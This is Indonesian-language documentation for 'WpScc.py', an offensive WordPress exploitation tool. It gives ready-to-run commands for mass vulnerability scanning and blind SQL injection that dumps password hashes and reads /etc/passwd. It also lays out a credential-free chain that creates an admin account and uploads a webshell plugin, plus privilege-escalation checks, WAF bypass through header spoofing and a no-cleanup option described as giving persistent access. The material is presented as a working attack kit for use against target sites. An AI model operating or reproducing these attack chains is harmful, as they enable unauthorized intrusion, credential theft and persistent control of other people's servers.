# WpScc — Dokumentasi Tool

> **Versi:** 1.0 (merged)
> **Author:** Ka01nq || Fsociety
> **Contact:** telegram:fsosia404 | discord:kinryy72 | tiktok:ka01nq
> **File:** `WpScc.py` — ~2000 baris Python 3
> **Dependency:** Tidak ada — murni Python 3 stdlib

---

## Daftar Isi

1. [Ringkasan Fitur](#ringkasan-fitur)
2. [Arsitektur & Cara Kerja](#arsitektur--cara-kerja)
3. [Vulnerabilitas yang Didukung](#vulnerabilitas-yang-didukung)
4. [8 Mode Operasi](#8-mode-operasi)
5. [Kelas-Kelas Inti](#kelas-kelas-inti)
6. [Pipeline Serangan Pre-Auth RCE](#pipeline-serangan-pre-auth-rce)
7. [Contoh Penggunaan Lengkap](#contoh-penggunaan-lengkap)
8. [Custom Header (-H)](#custom-header-h)
9. [Struktur File](#struktur-file)
10. [Tips & Catatan](#tips--catatan)

---

## Ringkasan Fitur

| Mode | Fungsi | Level |
|------|--------|-------|
| `--scan` | Fingerprint WP + deteksi batch route-confusion | Recon |
| `--check` | Konfirmasi blind SQLi (content + time oracle) | Recon |
| `--dump` | Ekstrak data via content-based blind SQLi | Extraction |
| `--read` | Ekstrak data via time-based blind SQLi | Extraction |
| `--sqli` | Direct `author__not_in` blind SQLi (CVE-2026-60137) | Exploitation |
| `--shell` | RCE via admin plugin upload (Post-Auth) | RCE |
| `--rce` | Pre-Auth RCE full chain tanpa credential | RCE |
| `--root-prereq` | Cek privilege escalation paths | Post-Exploit |

### Fitur Utama

- **Zero dependency** — cuma Python 3 stdlib, tinggal `python3 WpScc.py`
- **8 mode serangan** dalam satu file
- **4 oracle SQLi** — content-based, time-based, boolean, UNION
- **Custom header** (`-H`) untuk bypass auth, proxy, WAF
- **Batch scan** — scan massal dari file targets
- **Auto fallback** — content oracle gagal → otomatis pindah ke time oracle
- **Interactive shell** (`-i`) untuk mode `--rce` dan `--shell`
- **Proxy support** (`--proxy`) untuk routing traffic
- **JSON output** (`-j`) untuk integrasi tool lain
- **Table prefix auto-detection** dari response target
- **Graceful cleanup** — hapus plugin shell setelah selesai

---

## Arsitektur & Cara Kerja

### Alur Umum

```
User → CLI (argparse) → Mode Handler (cmd_*) → Client → Target WordPress
                                    ↓
                          SQLi Engine / AdminCreator / PreAuthRCE
                                    ↓
                          Output: data, shell, atau status
```

### 4 Layer

| Layer | Komponen | Fungsi |
|-------|----------|--------|
| **Transport** | `Client`, `DirectClient` | Kirim request HTTP, handle redirect, TLS, proxy, cookie, custom header |
| **SQLi Engine** | `ContentBlindSQLi`, `TimeBlindSQLi`, `DirectBlindSQLi`, `UnionSQLi` | Eksekusi SQL injection via berbagai oracle |
| **Exploitation** | `AdminCreator`, `AdminSession`, `PreAuthRCE` | Ubah SQLi akses jadi admin, lalu RCE |
| **Command** | `cmd_*` functions | Orkestrasi pipeline per mode |

### Transport: Client vs DirectClient

| | `Client` | `DirectClient` |
|---|---|---|
| **Endpoint** | Batch route (`/wp/v2/batch`) | Custom facilitating endpoint |
| **Payload** | Batch array JSON ke REST API | Query parameter langsung ke sink |
| **Vulnerabilitas** | CVE-2026-63030 (route confusion) | CVE-2026-60137 (author__not_in) |
| **Header custom** | Via `-H` flag | Via `-H` flag |

Keduanya mendukung:
- Custom header (`-H "Authorization: Bearer xxx"`)
- HTTP proxy (`--proxy`)
- TLS tanpa verifikasi (self-signed certs)
- Timeout configurable

---

## Vulnerabilitas yang Didukung

### CVE-2026-63030 — Batch Route Confusion (Pre-Auth)

**Target:** WordPress 6.9.x

**Bug:** REST API batch endpoint (`/wp/v2/batch`) melakukan normalisasi path secara keliru. Ketika path dimulai dengan `///` (triple slash), parser internal WordPress kebingungan dan mengizinkan metode yang seharusnya memerlukan autentikasi.

**Eksploitasi oleh WpScc:**
1. Kirim request batch dengan path `"///"` dan method `"POST"` ke `/wp/v2/batch`
2. Batch router salah parse → izinkan akses ke endpoint terproteksi
3. Response berisi marker seperti `parse_path_failed`, `block_cannot_read`, atau `rest_batch_not_allowed`
4. Marker ini dikonfirmasi oleh `Client.confusion()`

### CVE-2026-60137 — author__not_in SQLi (Pre-Auth)

**Target:** WordPress 6.8.x (dengan plugin/theme yang mem-forward parameter)

**Bug:** Parameter `author__not_in` yang dikirim via query string tidak di-cast ke integer oleh beberapa plugin/theme. Ketika sampai ke `WP_Query`, nilai string masuk langsung ke SQL tanpa sanitasi.

**Eksploitasi oleh WpScc:**
1. Kirim `author__not_in=SLEEP(5)` ke facilitating endpoint
2. Jika response delay 5 detik → SQLi terkonfirmasi (time-based)
3. Atau gunakan `--true-contains` untuk boolean oracle yang lebih cepat
4. Ekstrak version, database, user, password hash via blind extraction

---

## 8 Mode Operasi

### 1. `--scan` — Exposure Scanner

Deteksi apakah target rentan terhadap batch route-confusion. Mendukung scan massal.

```bash
# Scan single target
python3 WpScc.py --scan http://target.com

# Scan massal dari file, 20 thread, output JSON
python3 WpScc.py --scan -f targets.txt -t 20 -j -o results.json
```

**Cara kerja:**
- Kirim batch request ke `/wp/v2/batch` dengan payload deteksi
- Cari marker `parse_path_failed`, `block_cannot_read`, `rest_batch_not_allowed`
- Jika marker ditemukan → target terpapar batch route confusion
- Progress bar untuk scan massal

---

### 2. `--check` — Konfirmasi SQLi

Validasi author__not_in SQLi, deteksi WP version, uji content-based dan time-based oracle.

```bash
python3 WpScc.py --check http://target.com
```

**Cara kerja:**
- Menguji content-based oracle: kirim payload true/false, bandingkan response
- Menguji time-based oracle: kirim `SLEEP(n)`, ukur latency
- Jika salah satu oracle merespons → SQLi terkonfirmasi
- Juga cek batch route-confusion markers
- Laporan: margin deteksi, confidence level

---

### 3. `--dump` — Content-Based Blind SQLi Dump

Ekstrak data menggunakan content-based oracle. Otomatis fallback ke time-based jika content oracle gagal.

```bash
# Dump semua user:password hash
python3 WpScc.py --dump http://target.com

# Dump custom query
python3 WpScc.py --dump http://target.com --query "SELECT option_value FROM wp_options WHERE option_name='siteurl'"

# Dengan proxy
python3 WpScc.py --dump http://target.com --proxy http://127.0.0.1:8080
```

**Cara kerja:**
- Extract data char-by-char menggunakan content-based oracle
- Bandingkan response body untuk true/false conditions
- Default: ekstrak version, db user, database name, user:password hash
- Jika content oracle tidak konsisten → otomatis fallback ke time-based
- Auto-detect table prefix dari response

---

### 4. `--read` — Time-Based Blind SQLi

Ekstrak data menggunakan time-based oracle dengan binary search.

```bash
# Preset queries
python3 WpScc.py --read http://target.com --preset users
python3 WpScc.py --read http://target.com --preset version
python3 WpScc.py --read http://target.com --preset database
python3 WpScc.py --read http://target.com --preset siteurl

# Custom expression
python3 WpScc.py --read http://target.com --expr "SELECT LOAD_FILE('/etc/passwd')"
```

**Presets tersedia:** `version`, `database`, `db_user`, `users`, `siteurl`

**Cara kerja:**
- Kirim `IF(ascii(substring(({query}),{pos},1))>{mid},{sleep},0)` berulang
- Binary search untuk efisiensi (log2 basis, bukan linear)
- Calibrate baseline latency sebelum ekstraksi

---

### 5. `--sqli` — Direct author__not_in SQLi

SQL injection langsung ke facilitating endpoint tanpa batch route.

```bash
# Boolean mode (cepat) — cari string di response
python3 WpScc.py --sqli http://target.com \
  --endpoint "/?shop_page=1" \
  --param "author_not_in" \
  --true-contains "Welcome"

# Time-based mode (default)
python3 WpScc.py --sqli http://target.com \
  --endpoint "/?some_route=1" \
  --param "author_not_in" \
  --delay 2 --repeats 3

# Dengan custom headers
python3 WpScc.py --sqli http://target.com \
  --endpoint "/?page=1" \
  --param "author_not_in" \
  -H "X-Forwarded-For: 127.0.0.1" \
  -H "Authorization: Bearer token123"
```

**Cara kerja:**
- `DirectClient` langsung ke facilitating endpoint
- Parameter dikirim via query string, bukan batch route
- Boolean mode: `--true-contains "substring"` → cari substring di response
- Time-based mode: `author__not_in=SLEEP(5)` → ukur delay
- Otomatis ekstrak: version, db_user, database, siteurl, user:hash

---

### 6. `--shell` — Post-Auth RCE via Plugin Upload

Upload webshell via admin dashboard, eksekusi command.

```bash
# Single command
python3 WpScc.py --shell http://target.com \
  --user admin --password "pass123" \
  --cmd "cat /etc/passwd"

# Interactive shell
python3 WpScc.py --shell http://target.com \
  --user admin --password "pass123" -i

# Tanpa cleanup (biarkan plugin tetap aktif)
python3 WpScc.py --shell http://target.com \
  --user admin --password "pass123" \
  --cmd "id" --no-cleanup
```

**Cara kerja:**
1. Login ke WordPress dashboard via `/wp-login.php`
2. Upload plugin PHP palsu yang berisi webshell
3. Plugin diaktifkan → endpoint RCE tersedia
4. Eksekusi command via webshell
5. Bersihkan plugin setelah selesai (kecuali `--no-cleanup`)

---

### 7. `--rce` — Pre-Auth RCE (Full Chain)

Full chain dari unauthenticated sampai RCE — tanpa credential.

```bash
# Single command
python3 WpScc.py --rce http://target.com --cmd id

# Interactive mode
python3 WpScc.py --rce http://target.com -i

# Dengan proxy untuk anonymization
python3 WpScc.py --rce http://target.com --proxy http://127.0.0.1:8080 --cmd "whoami"
```

**Cara kerja (full chain):**
1. **AdminCreator** membuat admin baru tanpa credential
2. **AdminSession** login dengan admin baru
3. Upload plugin webshell → eksekusi command
4. Cleanup plugin setelah selesai

---

### 8. `--root-prereq` — Root Prerequisite Check

Jalankan diagnostic untuk cek privilege escalation paths setelah dapat RCE.

```bash
python3 WpScc.py --root-prereq http://target.com \
  --user admin --password "pass123"
```

**Yang dicek:**
- `whoami` — user saat ini
- `id` — groups
- `uname -a` — kernel version
- `sudo -n true` — sudo tanpa password
- `find / -perm -4000` — SUID binaries
- `cat /proc/1/cgroup` — container detection
- `test -f /.dockerenv` — Docker env check

---

## Contoh Penggunaan Lengkap

### Skenario 1: Recon Cepat

```bash
# Step 1: Scan target
python3 WpScc.py --scan http://target.com

# Step 2: Check SQLi
python3 WpScc.py --check http://target.com

# Step 3: Dump credentials
python3 WpScc.py --dump http://target.com
```

### Skenario 2: Full Kill Chain (Unauthenticated → RCE)

```bash
# One-shot: dari nol sampai command execution
python3 WpScc.py --rce http://target.com --cmd "cat /etc/passwd"

# Atau interactive
python3 WpScc.py --rce http://target.com -i
```

### Skenario 3: Batch Scanning

```bash
# Siapkan file targets.txt (satu URL per baris)
echo "http://site1.com" > targets.txt
echo "http://site2.com" >> targets.txt
echo "http://site3.com" >> targets.txt

# Scan semua, 20 thread, output JSON
python3 WpScc.py --scan -f targets.txt -t 20 -j -o results.json
```

### Skenario 4: SQLi Direct dengan Boolean Oracle

```bash
# Cepat — cari string spesifik di response
python3 WpScc.py --sqli http://target.com \
  --endpoint "/?shop_page=1" \
  --param "author_not_in" \
  --true-contains "My WordPress"

# Ekstrak semua data
python3 WpScc.py --sqli http://target.com \
  --endpoint "/?page=1" \
  --param "author_not_in" \
  --true-contains "admin"
```

### Skenario 5: Post-Auth dengan Custom Header

```bash
# Login pakai credential + kirim header tambahan
python3 WpScc.py --shell http://target.com \
  --user admin --password "P@ssw0rd!" \
  -H "X-Forwarded-For: 10.0.0.1" \
  -H "Cookie: wp-settings-1=editor%3Dtinymce" \
  --cmd "wp option get siteurl --allow-root"
```

### Skenario 6: Data Extraction via Time-Based

```bash
# Preset: ambil semua user
python3 WpScc.py --read http://target.com --preset users

# Custom query: ambil semua options
python3 WpScc.py --read http://target.com \
  --expr "SELECT GROUP_CONCAT(option_name,0x3a,option_value) FROM wp_options"

# Dengan delay lebih tinggi untuk target sensitif
python3 WpScc.py --read http://target.com \
  --preset version --delay 3 --repeats 5
```

### Skenario 7: Post-Exploit Enumeration

```bash
# Setelah dapat shell
python3 WpScc.py --root-prereq http://target.com \
  --user admin --password "pass123"
```

---

## Custom Header (-H)

Flag `-H` / `--header` bisa diulang untuk menambahkan multiple header ke **semua mode**:

```bash
python3 WpScc.py --sqli http://target.com \
  -H "Authorization: Bearer eyJhb..." \
  -H "X-Forwarded-For: 127.0.0.1" \
  -H "Cookie: session=abc" \
  --endpoint "/?page=1" --param "author_not_in"
```

**Kapan perlu:**
- Target membutuhkan authentication header
- Bypass IP restriction dengan `X-Forwarded-For`
- Session cookie untuk target yang partially authenticated
- Custom headers yang diminta oleh plugin/theme facilitating endpoint
- WAF bypass dengan header spoofing

---

## Kelas-Kelas Inti

### Transport

| Kelas | Fungsi |
|-------|--------|
| `Resp` | Dataclass: status, elapsed, body. Method `json()` |
| `Client` | REST API client untuk batch route. Mendukung proxy, TLS, custom headers, POST redirect handling |
| `DirectClient` | Direct HTTP client untuk facilitating endpoint. Mendukung boolean & time oracle |

### SQLi Engine

| Kelas | Oracle | Kelebihan |
|-------|--------|-----------|
| `ContentBlindSQLi` | Content comparison | Cepat, tidak butuh waktu |
| `TimeBlindSQLi` | SLEEP response delay | Bekerja tanpa error message |
| `DirectBlindSQLi` | Boolean (true_contains) atau Time | Untuk CVE-2026-60137, langsung ke sink |
| `UnionSQLi` | UNION SELECT | Eksekusi query langsung, butuh jumlah kolom yang tepat |

### Exploitation

| Kelas | Fungsi |
|-------|--------|
| `AdminCreator` | Membuat admin baru tanpa credential via UNION SQLi + Customizer poison |
| `_PoisonGraph` | Merancang changeset graph untuk Customizer exploit |
| `AdminSession` | Login ke dashboard, upload plugin, jalankan command |
| `PreAuthRCE` | Full chain: SQLi → admin creation → plugin upload → RCE |
| `CreatedAdmin` | Dataclass: username, password, email, admin_id |

---

## Pipeline Serangan Pre-Auth RCE

Alur lengkap ketika menjalankan `--rce`:

```
STEP 1: AdminCreator.create()
  ├── UnionSQLi → recover table prefix (wp_)
  ├── UNION SELECT → find existing admin user ID
  ├── Generate 3 loopback URLs untuk oEmbed seed
  ├── Buat post berisi [embed] shortcodes
  ├── Cache oEmbed via REST API
  ├── Recover 3 oEmbed cache IDs
  └── _PoisonGraph → generate 7 post rows untuk Customizer exploit

STEP 2: Client.render_union(rows, tail=[...])
  ├── Kirim batch request berisi 7+2 posts
  ├── Batch route confusion → bypass autentikasi
  ├── Customizer changeset terpoison
  ├── Admin user baru ter-register via /wp/v2/users
  └── Return: CreatedAdmin(username, password, email, admin_id)

STEP 3: AdminSession.login(user, pw)
  ├── GET /wp-login.php (ambil nonce)
  ├── POST login credentials
  ├── Cookie-based session aktif
  └── Return: True jika login berhasil

STEP 4: AdminSession.upload_plugin(shell_code)
  ├── GET /plugin-install.php?tab=upload (ambil nonce)
  ├── POST plugin ZIP via multipart/form-data
  ├── Plugin activate → webshell endpoint aktif
  └── Return: URL webshell

STEP 5: AdminSession.run_cmd(cmd)
  ├── POST ke webshell endpoint
  ├── Execute system command
  └── Return: command output
```

---

## Struktur File

```
WpScc.py (~2000 baris)
│
├── Imports & Constants (baris 1-60)
│   ├── UA, TIMEOUT, DEFAULT_DELAY, _PRIMER, _MARKER_CODES
│   └── Oemdes, marker codes, primer payload
│
├── Helper Functions (baris 60-153)
│   ├── _vkey() — version key parsing
│   ├── _hex() — string to hex encoding
│   ├── _post_row() — generate batch post row
│   ├── _prog(), _clear() — progress bar
│   ├── _parse_headers() — convert header list to dict
│   ├── _is_local() — check if URL is localhost
│   ├── _confirm_authorization() — interactive auth prompt
│   ├── banner(), info(), good(), bad(), warn(), show()
│   └── Output helpers
│
├── _KeepPost (baris 154-163)
│   └── HTTP redirect handler yang preserve POST method
│
├── cmd_scan (baris 223-245)
│   └── Scan mode handler
│
├── Client (baris 273-400)
│   ├── __init__(base, timeout, rest_route, proxy, headers)
│   ├── _raw(url, payload) — send POST dengan custom headers
│   ├── render(rows) — render batch request
│   ├── render_union(rows, tail) — render + tail requests
│   ├── rest_get(path, params) — GET REST API
│   ├── confusion() — detect batch route confusion markers
│   └── drop_nonce_url(path) — strip nonce from URL
│
├── DirectClient (baris 402-453)
│   ├── __init__(base_url, endpoint, param, timeout, proxy, headers, true_contains)
│   ├── inject(author_not_in) — send payload to facilitating endpoint
│   └── rows(queries) — multi-query via UNION
│
├── DirectBlindSQLi (baris 455-550)
│   ├── confirm() — verify injection point
│   ├── calibrate() — measure response times
│   ├── extract(query) — extract data via boolean/time oracle
│   ├── length(query) — extract string length
│   └── preset(name) — preset queries (version, database, etc.)
│
├── ContentBlindSQLi (baris 552-589)
│   ├── confirm() — content-based oracle
│   ├── extract(query) — char-by-char extraction
│   └── integer(query) — numeric extraction
│
├── UnionSQLi (baris 590-644)
│   ├── available() — check UNION available
│   ├── extract(query) — direct extraction
│   └── integer(query) — numeric extraction
│
├── TimeBlindSQLi (baris 645-758)
│   ├── calibrate() — baseline latency
│   ├── confirm() — time-based oracle
│   └── extract(query) — binary search extraction
│
├── AdminCreator (baris 766-841)
│   ├── create() — full admin creation pipeline
│   ├── _prefix() — recover table prefix
│   ├── _admin_id() — find existing admin
│   ├── _loopback_urls() — generate oEmbed seed URLs
│   ├── _prime_oembed() — create seed post
│   ├── _oembed_ids() — recover oEmbed cache IDs
│   └── _changeset() — generate Customizer changeset
│
├── _PoisonGraph (baris 844-869)
│   └── rows(changeset, trigger_url) — generate exploit post graph
│
├── AdminSession (baris 872-948)
│   ├── login(user, pw) — authenticate
│   ├── upload_plugin(code) — upload & activate webshell
│   ├── run_cmd(cmd) — execute via webshell
│   ├── _get(), _post(), _get_nonce() — HTTP helpers
│   └── cleanup() — remove webshell plugin
│
├── PreAuthRCE (baris 949-1468)
│   ├── run(cmd) — full pre-auth chain
│   ├── _ensure_admin() — create admin if needed
│   ├── _try_rest_login() — REST API login
│   ├── _try_batch_login() — batch route login
│   └── _shellexec(cmd) — execute via uploaded plugin
│
├── Mode Handlers (baris 1470-1840)
│   ├── cmd_check() — confirm SQLi
│   ├── cmd_read() — time-based extraction
│   ├── cmd_dump() — content-based dump
│   ├── cmd_sqli() — direct author__not_in SQLi
│   ├── cmd_shell() — post-auth RCE
│   ├── cmd_rce() — pre-auth RCE
│   └── cmd_root_prereq() — root prerequisite check
│
├── main() (baris 1846+)
│   ├── Argparse setup (mutually exclusive modes)
│   ├── Target resolution
│   └── Handler dispatch
│
└── if __name__ == "__main__": main()
```

---

## Tips & Catatan

1. **`--rce` mode** mencoba membuat admin baru. Jika target sudah patched untuk CVE-2026-63030, mode ini akan gagal.
2. **`--sqli` mode** membutuhkan facilitating endpoint yang vulnerable ke CVE-2026-60137. Tidak semua WordPress instance memiliki endpoint seperti ini.
3. **TLS verification dinonaktifkan** secara default untuk kompatibilitas dengan self-signed certs.
4. **Rate limiting:** Default delay 0.15 detik antar request. Naikkan dengan `--delay` dan `--repeats` jika target sensitif terhadap rate limit.
5. **Post-auth modes** (`--shell`, `--root-prereq`) membutuhkan credential admin yang valid atau keberhasilan pre-auth admin creation.
6. **`--dump` auto-fallback:** Jika content-based oracle tidak konsisten, tool otomatis beralih ke time-based oracle tanpa intervensi manual.
7. **Interactive mode** (`-i`) tersedia untuk `--rce` dan `--shell` — kasih command satu per satu.
8. **`--no-cleanup`** biarkan webshell plugin tetap aktif di target setelah selesai. Berguna untuk persistent access.
9. **Custom header** (`-H`) bisa diulang berkali-kali untuk multiple headers.
10. **`kalk` di menu = `check`** — cuma typo internal yang sudah diperbaiki di help text.
